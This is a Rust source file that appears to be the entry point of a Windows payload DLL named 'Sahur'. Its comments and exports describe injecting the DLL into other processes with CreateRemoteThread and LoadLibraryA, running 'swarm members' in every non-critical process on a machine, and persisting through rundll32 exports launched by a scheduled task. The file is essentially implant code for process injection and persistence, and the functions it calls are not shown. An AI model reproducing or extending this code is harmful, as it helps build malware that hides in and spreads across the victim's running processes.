//! The real Sahur payload DLL, loaded three ways:
//!
//!  - remote injection (CreateRemoteThread LoadLibraryA): DllMain
//!    self-starts a member thread. Safe here because the host is a
//!    fully-initialized process (the static-TLS race only exists during
//!    loader-init); the member thread sleeps past the loader lock before
//!    touching Rust std, and stays dormant outside the active session.
//!    This is the ONLY way swarm members come up — every non-critical
//!    process on the box is a potential host.
//!  - rundll32 loader (scheduled task / manual): the `DeploySystem` and
//!    `Deploy` exports below. DllMain does NOT self-start for rundll32
//!    hosts — the loader exits when the export returns, and a transient
//!    member winning mastership would cause churn.
//!  - `SahurStart`: manual member boot via rundll32/exe.

#[no_mangle]
pub unsafe extern "system" fn SahurStart() {
    sahur::dlog("dll: SahurStart");
    if !sahur::join_member_once() { return; }
    sahur::run_swarm();
}

/// rundll32 loader entry points (signature per the rundll32 convention;
/// all parameters ignored). DllMain skips member boot for rundll32 hosts,
/// so these are safe to call — see `host_is_rundll32`.
#[no_mangle]
pub unsafe extern "system" fn DeploySystem(
    _hwnd: *mut core::ffi::c_void, _hinst: *mut core::ffi::c_void,
    _cmd: *mut u8, _show: i32,
) {
    sahur::dlog("dll: DeploySystem");
    sahur::run_deploy_system();
}

#[no_mangle]
pub unsafe extern "system" fn Deploy(
    _hwnd: *mut core::ffi::c_void, _hinst: *mut core::ffi::c_void,
    _cmd: *mut u8, _show: i32,
) {
    sahur::dlog("dll: Deploy");
    sahur::run_deploy();
}

#[no_mangle]
pub unsafe extern "system" fn DllMain(
    _hinst: *mut core::ffi::c_void,
    reason: u32,
    _reserved: *mut core::ffi::c_void,
) -> i32 {
    const DLL_PROCESS_ATTACH: u32 = 1;
    if reason == DLL_PROCESS_ATTACH {
        sahur::dlog("dll: attach");
        if !sahur::host_is_rundll32() {
            sahur::start_injected_member();
        }
    }
    1
}
